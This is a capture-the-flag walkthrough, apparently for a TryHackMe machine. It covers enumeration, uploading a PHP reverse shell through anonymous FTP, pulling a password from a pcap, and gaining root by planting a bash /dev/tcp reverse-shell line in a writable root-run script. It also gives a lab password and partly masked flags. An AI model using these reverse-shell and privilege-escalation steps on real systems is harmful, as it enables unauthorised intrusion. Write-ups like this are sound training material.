1. Started with an Nmap Scan and found 3 open ports:
    PORT   STATE SERVICE VERSION
    21/tcp open  ftp     vsftpd 3.0.3
    22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
    80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
    Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

2. Enumerated web directories using the Gobuster tool and found /files dir  

 ===============================================================
  Starting gobuster in directory enumeration mode
  ===============================================================
  .htpasswd            (Status: 403) [Size: 278]
  .htaccess            (Status: 403) [Size: 278]
  .hta                 (Status: 403) [Size: 278]
  files                (Status: 301) [Size: 314] [--> http://10.48.137.123/files/]
  index.html           (Status: 200) [Size: 808]
  server-status        (Status: 403) [Size: 278]
  Progress: 4613 / 4613 (100.00%)
  ===============================================================
  Finished
  ===============================================================

3. After moving to  http://10.48.137.123/files/, found notice.txt file, which read
  "Whoever is leaving these damn Among Us memes in this share, it IS NOT FUNNY. People downloading documents from our website will think we are a joke! Now I dont know who it is, but Maya is looking pretty sus."

4. Anonymous login for FTP service was enabled; connected and was able to upload files; uploaded PHP reverse shell.

5. Started a netcat listener in my terminal, which gave access as www-data, where recipe.txt was found. 
  Secret recipe: love

6. Spawned a interactive terminal using python3 -c 'import pty;pty.spawn("/bin/bash")'  

7. Found suspicious.pcapng file in the Incidents directory which was transferred to my terminal using netcat. Upon analysis with Wireshark,
   found that the user had attempted 'c4ntg3t3n0ughsp1c3' as a password  for www-data multiple times, which returned incorrect password
   Password for lennie: c4ntg3t3n0ughsp1c3

8. Changed user to lennie using the sudo su command and found the user.txt file which had the flag 
    flag: THM{03ce36..............1e46c0e79}

9.  Also found /planner.sh in the scripts directory, run as root at /home/lennie/scripts, which had a $LIST variable that writes to startup_list.txt
    and executes another script /etc/print.sh. This script echoes Done!. Although /planner.sh was not editable, /etc/print.sh was editable. 
    Gained root access by adding reverse shell code in the script: 
    shell code: /bin/bash -c 'bash -i >& /dev/tcp/attacker ip/port 0>&1'

10. Successfully escalated to the root user and captured the root flag in the root.txt file
    Flag: THM{f963aa....................c3d76d}









